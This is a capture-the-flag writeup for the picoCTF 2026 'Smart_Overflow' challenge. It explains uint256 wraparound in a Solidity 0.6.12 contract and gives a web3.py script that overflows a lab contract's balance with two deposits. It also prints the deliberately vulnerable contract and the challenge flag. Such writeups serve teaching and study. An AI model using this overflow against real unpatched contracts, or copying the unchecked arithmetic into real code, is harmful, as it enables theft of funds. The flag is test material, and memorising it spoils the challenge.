# Smart_Overflow — picoCTF 2026 Writeup

**Challenge:** Smart_Overflow  
**Category:** Blockchain  
**Difficulty:** Medium  
**Platform:** picoCTF 2026  
**Writeup by:** zham  
**Flag:** picoCTF{Sm4r7_OverFL0ws_ExI5t_01762532}  

---

## Description

> Welcome! The contract tracks balances using uint256 math. It should be impossible to get the flag… Eth node address: mysterious-sea.picoctf.net:56275

**Hint 1:** What happens when balances[msg.sender] becomes smaller after a deposit?

## Background Knowledge (Read This First!)

### What is a Smart Contract?

A smart contract is code that runs on the Ethereum blockchain. Once deployed, anyone can call its functions. This challenge uses a Solidity contract — Solidity is the programming language for Ethereum smart contracts.

### What is uint256?

uint256 is an unsigned 256-bit integer — it can only hold values from 0 to 2^256 - 1. There is no negative number. If you try to go above the maximum, it wraps back to 0 — this is called an **integer overflow**.

```bash
2^256 - 1 + 1 = 0   (overflows back to zero)
```

### Solidity 0.6.x has no overflow protection

Solidity 0.8.0 and above added automatic overflow checks that revert the transaction. This contract uses pragma solidity ^0.6.12 — meaning overflows happen silently with no error thrown.

### What is web3.py?

web3.py is a Python library for interacting with the Ethereum blockchain — sending transactions, calling functions, and reading state.

## Solution

### Step 1 — Install Foundry

![Terminal session showing the solve](assets/Smart_Overflow/session.png)

```bash
┌──(zham㉿kali)-[~]
└─$ curl -L https://foundry.paradigm.xyz | bash

┌──(zham㉿kali)-[~]
└─$ source /home/zham/.zshenv

┌──(zham㉿kali)-[~]
└─$ foundryup
```

### Step 2 — Install web3.py

```bash
┌──(zham㉿kali)-[~]
└─$ pip install web3 --break-system-packages
```

### Step 3 — Write the Exploit Script

```bash
┌──(zham㉿kali)-[~]
└─$ nano solve_overflow.py
from web3 import Web3

# Connection
rpc = "http://mysterious-sea.picoctf.net:56275"
w3 = Web3(Web3.HTTPProvider(rpc))

# Details from the UI
private_key = "0x45cf0d18c9f52d799fc786d107bbb62ba8f4273a01a3769fcf4f2dea25662d5a"
player = "0xCEf6BEAF16291AFe0EE2C35d292f4880d28e2C11"
bank = "0x6D8da4B12D658a36909ec1C75F81E54B8DB4eBf9"

# ABI
abi = [
    {"name": "deposit", "type": "function", "inputs": [{"name": "amount", "type": "uint256"}], "outputs": []},
    {"name": "getFlag", "type": "function", "inputs": [], "outputs": [{"name": "", "type": "string"}]},
    {"name": "revealed", "type": "function", "inputs": [], "outputs": [{"name": "", "type": "bool"}]},
]

contract = w3.eth.contract(address=bank, abi=abi)

def send_tx(fn):
    tx = fn.build_transaction({
        "from": player,
        "nonce": w3.eth.get_transaction_count(player),
        "gas": 100000,
        "gasPrice": w3.eth.gas_price,
    })
    signed = w3.eth.account.sign_transaction(tx, private_key)
    txhash = w3.eth.send_raw_transaction(signed.raw_transaction)
    print(f"[*] tx sent: {txhash.hex()}")
    w3.eth.wait_for_transaction_receipt(txhash)
    print("[*] confirmed!")

# Step 1 - deposit 1
print("[*] Step 1: depositing 1...")
send_tx(contract.functions.deposit(1))

# Step 2 - deposit max uint256 to overflow
MAX = 2**256 - 1
print(f"[*] Step 2: depositing max uint256 ({MAX}) to overflow...")
send_tx(contract.functions.deposit(MAX))

# Step 3 - get flag
print("[*] Step 3: getting flag...")
flag = contract.functions.getFlag().call({"from": player})
print(f"\n[+] FLAG: {flag}")
```

Save with Ctrl+O then Enter then Ctrl+X.

### Step 4 — Run the Exploit

![The flag in the terminal output](assets/Smart_Overflow/flag.png)

```bash
┌──(zham㉿kali)-[~]
└─$ python3 solve_overflow.py
[*] Step 1: depositing 1...
[*] tx sent: d7bb4e77f5927c1452c86217251a8f3b457bc47a808f0a438a6b5d9502d5996c
[*] confirmed!
[*] Step 2: depositing max uint256 (115792089237316195423570985008687907853269984665640564039457584007913129639935) to overflow...
[*] tx sent: 9f075f76f4a7f91d9b8b8b7b221376a8a404415697b8eb322e615b6993ffef7b
[*] confirmed!
[*] Step 3: getting flag...
[+] FLAG: picoCTF{Sm4r7_OverFL0ws_ExI5t_01762532}
```

Got the flag.

## Tools Used

| Tool | Purpose | Level |
|---|---|---|
| web3.py | Connect to Ethereum node and send transactions | Medium |
| Foundry | Ethereum development toolkit | Medium |
| Python | Automate the exploit | Easy |

## Key Takeaways

- Solidity 0.6.x has no overflow protection — always use 0.8.0+ or OpenZeppelin’s SafeMath library
- uint256 wraps around silently in old Solidity — 2^256 - 1 + 1 = 0 with no error thrown
- Integer overflows exist on-chain too — this is how the BEC token hack happened in real life
- The flag Sm4r7_OverFL0ws_ExI5t decodes to “Smart Overflows Exist” — overflows are not just a binary exploitation problem

## The Vulnerable Contract

```bash
pragma solidity ^0.6.12;

contract IntOverflowBank {
    mapping(address => uint256) public balances;

    function deposit(uint256 amount) external {
        uint256 oldBalance = balances[msg.sender];
        balances[msg.sender] = balances[msg.sender] + amount;  // no overflow check

        if (!revealed && balances[msg.sender] < amount) {      // overflow detected here
            revealed = true;
            emit FlagRevealed(flag);                           // reveals flag
        }
    }

    function getFlag() external view returns (string memory) {
        require(revealed, "Flag not revealed yet");
        return flag;
    }
}
```

### The Win Condition

```bash
if (!revealed && balances[msg.sender] < amount)
```

After a deposit, if the resulting balance is less than the amount deposited, it means the balance wrapped around (overflowed). The contract treats this as the trigger to reveal the flag.

## Why Two Deposits?

| Deposit | Amount | Balance After |
|---|---|---|
| Deposit 1 | 1 | 1 |
| Deposit 2 | 2^256 - 1 | 1 + (2^256 - 1) = 2^256 = 0 — overflow |

After deposit 2: balance is 0, but amount was 2^256 - 1. Since 0 < 2^256 - 1 is true, the win condition triggers and the flag is revealed.
